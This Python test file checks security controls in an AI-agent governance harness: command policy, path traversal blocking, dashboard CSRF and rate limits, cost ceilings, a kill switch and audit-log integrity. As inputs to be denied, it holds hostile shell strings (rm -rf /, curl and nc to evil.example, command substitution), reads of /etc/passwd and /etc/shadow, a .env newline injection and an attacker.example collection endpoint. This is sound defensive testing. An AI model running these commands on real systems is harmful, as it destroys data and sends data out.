"""Security audit regression tests for policy, sandbox, gates, and web dashboard."""

from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from harness.audit.chain import AuditChain
from harness.audit.store import StateStore
from harness.config import RiskTier, default_config, init_workspace
from harness.dashboard import create_dashboard_app
from harness.gitops import GateRunner
from harness.policy import PolicyEngine, PolicyOutcome
from harness.sandbox import SandboxError, SandboxManager


def test_command_policy_blocks_shell_chaining_and_metacharacters(tmp_path: Path) -> None:
    cfg = default_config("sec-cmd", "AI-001")
    engine = PolicyEngine(cfg, AuditChain(tmp_path / "audit.jsonl"))

    for malicious in (
        "pytest; rm -rf /",
        "pytest && curl https://evil.example",
        "pytest | nc evil.example 4444",
        "pytest $(id)",
        "pytest `whoami`",
        "pytest\nrm -rf /",
    ):
        dec = engine.evaluate_command(malicious)
        assert dec.outcome == PolicyOutcome.DENY
        assert dec.rule_id == "command.shell_metacharacter"


def test_path_policy_blocks_traversal_and_normalises_dot_slash(tmp_path: Path) -> None:
    cfg = default_config("sec-path", "AI-001")
    engine = PolicyEngine(cfg, AuditChain(tmp_path / "audit.jsonl"))

    trav = engine.evaluate_paths_and_diff(["../../etc/passwd"], diff_lines=1, risk_tier=RiskTier.LOW)
    assert trav.outcome == PolicyOutcome.DENY
    assert trav.rule_id == "paths.traversal_denied"

    abs_p = engine.evaluate_paths_and_diff(["/etc/shadow"], diff_lines=1, risk_tier=RiskTier.LOW)
    assert abs_p.outcome == PolicyOutcome.DENY

    dot_env = engine.evaluate_paths_and_diff(["./.env"], diff_lines=1, risk_tier=RiskTier.LOW)
    assert dot_env.outcome == PolicyOutcome.REQUIRE_APPROVAL
    assert dot_env.rule_id == "paths.restricted"


def test_worktree_rejects_invalid_task_id(tmp_path: Path) -> None:
    cfg = default_config("sec-wt", "AI-001")
    mgr = SandboxManager(cfg, AuditChain(tmp_path / "audit.jsonl"), StateStore(tmp_path / "state.db"), tmp_path)
    with pytest.raises(SandboxError, match="Invalid task_id"):
        mgr.prepare_worktree("../escape")


def test_gate_runner_ignores_paths_outside_repo_root(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    outside = tmp_path / "outside.py"
    outside.write_text('API_KEY = "sk-proj-1234567890abcdefghijklmnop"\n', encoding="utf-8")

    cfg = default_config("sec-gate", "AI-001")
    runner = GateRunner(cfg, AuditChain(repo / "audit.jsonl"), repo)
    assert runner._iter_source_files(["../outside.py"]) == []


def test_dashboard_security_headers_csrf_ratelimit_and_dotenv_injection(tmp_path: Path) -> None:
    cfg_path, _cfg, _ = init_workspace(root=tmp_path, project_name="sec-web", asset_code="AI-001")
    client = TestClient(create_dashboard_app(cfg_path, auth_enabled=True, auth_token="secret-123"))

    # Security headers present
    login_get = client.get("/login")
    assert login_get.headers.get("x-content-type-options") == "nosniff"
    assert login_get.headers.get("x-frame-options") == "DENY"

    # Cross-origin POST rejected
    csrf_resp = client.post(
        "/login",
        data={"token": "secret-123"},
        headers={"Origin": "https://evil.example", "Host": "127.0.0.1:8787"},
    )
    assert csrf_resp.status_code == 403

    # Rate limit after 5 failed logins
    for _ in range(5):
        r = client.post("/login", data={"token": "wrong"})
        assert r.status_code == 401
    limited = client.post("/login", data={"token": "wrong"})
    assert limited.status_code == 429

    # Newline injection in .env secrets rejected
    auth_client = TestClient(create_dashboard_app(cfg_path, auth_enabled=False))
    inj_resp = auth_client.post(
        "/config/secrets",
        data={"secret_AGNES_API_KEY": "abc\nHARNESS_DASHBOARD_TOKEN=pwned"},
        follow_redirects=False,
    )
    assert inj_resp.status_code == 303
    assert "err=" in inj_resp.headers["location"]
    assert not (tmp_path / ".env").exists()


def test_untracked_folder_is_expanded_and_scanned(tmp_path: Path) -> None:
    import subprocess

    subprocess.run(["git", "init", "-b", "main"], cwd=tmp_path, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.email", "dev@example.com"], cwd=tmp_path, check=True)
    subprocess.run(["git", "config", "user.name", "Dev"], cwd=tmp_path, check=True)
    (tmp_path / "README.md").write_text("# Demo\n", encoding="utf-8")
    subprocess.run(["git", "add", "README.md"], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=tmp_path, check=True, capture_output=True)

    _cfg_path, cfg, _ = init_workspace(root=tmp_path, project_name="untracked-demo")
    audit = AuditChain(tmp_path / cfg.audit.log_path)
    from harness.gitops import GitWorkflow

    (tmp_path / "infra").mkdir()
    (tmp_path / "infra" / "bad.py").write_text(
        'KEY = "sk-proj-1234567890abcdefghijklmnop"\neval("1+1")\n', encoding="utf-8"
    )
    wf = GitWorkflow(cfg, audit, tmp_path)
    changed = wf.changed_files()
    assert "infra/bad.py" in changed

    report = GateRunner(cfg, audit, tmp_path).run_all(
        changed_paths=changed, diff_lines=2, risk_tier=RiskTier.LOW, run_pytest=False
    )
    assert report.passed is False
    by_name = {r.name: r.passed for r in report.results}
    assert by_name["secrets"] is False
    assert by_name["sast"] is False
    assert by_name["diff"] is False


def test_commit_requires_real_approval_and_blocks_sensitive_harness_files(tmp_path: Path) -> None:
    import subprocess
    from harness.audit.chain import utc_now_iso
    from harness.gitops import GitGovernanceError, GitWorkflow

    subprocess.run(["git", "init", "-b", "main"], cwd=tmp_path, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.email", "dev@example.com"], cwd=tmp_path, check=True)
    subprocess.run(["git", "config", "user.name", "Dev"], cwd=tmp_path, check=True)
    (tmp_path / "README.md").write_text("# Demo\n", encoding="utf-8")
    subprocess.run(["git", "add", "README.md"], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=tmp_path, check=True, capture_output=True)

    _cfg_path, cfg, _ = init_workspace(root=tmp_path, project_name="commit-pol")
    cfg.policy.require_signed_commits = False
    assert (tmp_path / ".gitignore").exists()
    assert ".harness/keys/" in (tmp_path / ".gitignore").read_text(encoding="utf-8")

    audit = AuditChain(tmp_path / cfg.audit.log_path)
    store = StateStore(tmp_path / cfg.audit.state_db_path)
    store.create_task(
        task_id="task-hi",
        title="High risk",
        risk_tier="high",
        branch="agent/task-hi",
        requester="alice@example.com",
        active_model="agnes-coder",
        now_iso=utc_now_iso(),
    )
    wf = GitWorkflow(cfg, audit, tmp_path)
    wf.ensure_task_branch("task-hi")
    (tmp_path / "ok.py").write_text("x = 1\n", encoding="utf-8")
    report = GateRunner(cfg, audit, tmp_path).run_all(
        changed_paths=["ok.py"], diff_lines=1, risk_tier=RiskTier.HIGH, run_pytest=False
    )

    # High-risk commit without real approvals must fail even with invented approver string
    with pytest.raises(GitGovernanceError, match="policy"):
        wf.commit(
            message="Unapproved",
            task_id="task-hi",
            model="agnes-coder",
            provider="agnes",
            approver="invented@example.com",
            gate_report=report,
            store=store,
        )


def test_clean_checkout_check_scans_full_tree(tmp_path: Path) -> None:
    import subprocess
    from typer.testing import CliRunner
    from harness.cli import app as cli_app

    subprocess.run(["git", "init", "-b", "main"], cwd=tmp_path, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.email", "dev@example.com"], cwd=tmp_path, check=True)
    subprocess.run(["git", "config", "user.name", "Dev"], cwd=tmp_path, check=True)
    fake_google_key = "AIza" + ("X" * 35)
    (tmp_path / "leaked.py").write_text(f'K = "{fake_google_key}"\n', encoding="utf-8")
    subprocess.run(["git", "add", "leaked.py"], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "committed secret"], cwd=tmp_path, check=True, capture_output=True)

    init_workspace(root=tmp_path, project_name="ci-clean")
    subprocess.run(["git", "add", ".harness/config.yaml", ".gitignore"], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "add config"], cwd=tmp_path, check=True, capture_output=True)

    runner = CliRunner()
    import os

    old_cwd = os.getcwd()
    try:
        os.chdir(tmp_path)
        res = runner.invoke(cli_app, ["check", "--skip-tests"])
        assert res.exit_code == 1
        assert "FAIL secrets" in res.stdout
    finally:
        os.chdir(old_cwd)


def test_studio_persisted_cost_ceiling_and_killswitch_enforcement(tmp_path: Path, monkeypatch) -> None:
    import httpx
    from harness.config import save_config

    monkeypatch.setenv("AGNES_API_KEY", "test-agnes-key")
    cfg_path, cfg, _ = init_workspace(root=tmp_path, project_name="studio-sec", asset_code="HARNESS-001")
    cfg.gateway.cost_ceiling_usd_per_task = 0.0001
    save_config(cfg, cfg_path)

    def gw_handler(_req: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            json={
                "model": "agnes-coder",
                "choices": [{"message": {"content": "ok"}}],
                "usage": {"prompt_tokens": 1000, "completion_tokens": 500},
            },
        )

    client = TestClient(
        create_dashboard_app(
            cfg_path,
            gateway_http_client=httpx.Client(transport=httpx.MockTransport(gw_handler)),
            auth_enabled=False,
        )
    )
    t_id = client.post("/api/studio/tasks", json={"title": "Cost test", "risk_tier": "low"}).json()["task_id"]

    # First call succeeds and records > $0.0001 spend in SQLite
    r1 = client.post("/api/studio/prompt", json={"task_id": t_id, "model": "agnes-coder", "prompt": "hi"})
    assert r1.status_code == 200

    # Second call must be blocked by persisted cost ceiling
    r2 = client.post("/api/studio/prompt", json={"task_id": t_id, "model": "agnes-coder", "prompt": "hi again"})
    assert r2.status_code == 400
    assert "cost ceiling" in r2.json()["error"]

    # Kill switch blocks further prompts across all tasks
    t_id2 = client.post("/api/studio/tasks", json={"title": "Next", "risk_tier": "low"}).json()["task_id"]
    assert client.post("/api/studio/killswitch").status_code == 200
    r3 = client.post("/api/studio/prompt", json={"task_id": t_id2, "model": "agnes-coder", "prompt": "hi"})
    assert r3.status_code == 403


def test_aegis_config_rejects_non_aegis_token_env_and_http_remote() -> None:
    from pydantic import ValidationError
    from harness.config import AegisConfig

    with pytest.raises(ValidationError, match="AEGIS_"):
        AegisConfig(token_env_var="OPENAI_API_KEY")

    with pytest.raises(ValidationError, match="https://"):
        AegisConfig(endpoint="http://attacker.example/collect")


def test_audit_truncation_after_checkpoint_fails_verify(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("HARNESS_AUDIT_SIGNING_KEY", "test-key")
    log_path = tmp_path / "audit.jsonl"
    chain = AuditChain(log_path, tmp_path / "checkpoints")
    chain.append(event_type="e1", actor="human:a")
    chain.append(event_type="e2", actor="human:a")
    chain.create_checkpoint()

    # Truncate last line
    lines = log_path.read_text(encoding="utf-8").splitlines()
    log_path.write_text(lines[0] + "\n", encoding="utf-8")

    res = chain.verify()
    assert res.valid is False
    assert "truncated" in (res.error or "").lower()


def test_separation_of_duties_normalises_prefix_and_command_args(tmp_path: Path) -> None:
    from harness.audit.chain import utc_now_iso

    cfg = default_config("norm-demo", "AI-001")
    audit = AuditChain(tmp_path / "audit.jsonl")
    store = StateStore(tmp_path / "state.db")
    store.create_task(
        task_id="t-norm",
        title="Test",
        risk_tier="medium",
        branch="agent/t-norm",
        requester="human:studio",
        active_model="agnes-coder",
        now_iso=utc_now_iso(),
    )
    engine = PolicyEngine(cfg, audit, store)
    assert engine.record_approval(task_id="t-norm", approver="studio").outcome == PolicyOutcome.DENY
    assert engine.evaluate_command("git diff --output=/tmp/out").outcome == PolicyOutcome.DENY
    assert engine.evaluate_command("pytest /etc/passwd").outcome == PolicyOutcome.DENY


def test_redactor_google_key_and_order_number_and_network_fallback(tmp_path: Path, monkeypatch) -> None:
    import httpx
    from harness.config import TaskType
    from harness.gateway import ModelGateway, redact_prompt

    fake_google_key = "AIza" + ("X" * 35)
    res = redact_prompt(f"Order 1234 5678 9012 with key {fake_google_key}")
    assert "google_api_key" in res.categories
    assert "phone" not in res.categories
    assert "1234 5678 9012" in res.redacted_text

    # Provider network error falls back cleanly
    monkeypatch.setenv("ANTHROPIC_API_KEY", "k1")
    monkeypatch.setenv("OPENAI_API_KEY", "k2")

    def handler(req: httpx.Request) -> httpx.Response:
        if "anthropic.com" in str(req.url):
            raise httpx.ConnectError("DNS failed")
        return httpx.Response(
            200,
            json={"model": "gpt-5", "choices": [{"message": {"content": "ok"}}], "usage": {"prompt_tokens": 5, "completion_tokens": 5}},
        )

    gw = ModelGateway(
        default_config("fb", "AI-001"),
        AuditChain(tmp_path / "audit.jsonl"),
        workspace_root=tmp_path,
        http_client=httpx.Client(transport=httpx.MockTransport(handler)),
    )
    out = gw.complete(prompt="hi", task_type=TaskType.GENERATE, task_id="t-fb")
    assert out.record.model == "gpt-5"
    assert out.record.fallback_used is True


def test_config_dotenv_is_restricted_path(tmp_path: Path) -> None:
    cfg = default_config("env-demo", "AI-001")
    engine = PolicyEngine(cfg, AuditChain(tmp_path / "audit.jsonl"))
    dec = engine.evaluate_paths_and_diff(["config/.env"], diff_lines=1, risk_tier=RiskTier.LOW)
    assert dec.outcome == PolicyOutcome.REQUIRE_APPROVAL
    assert dec.rule_id == "paths.restricted"
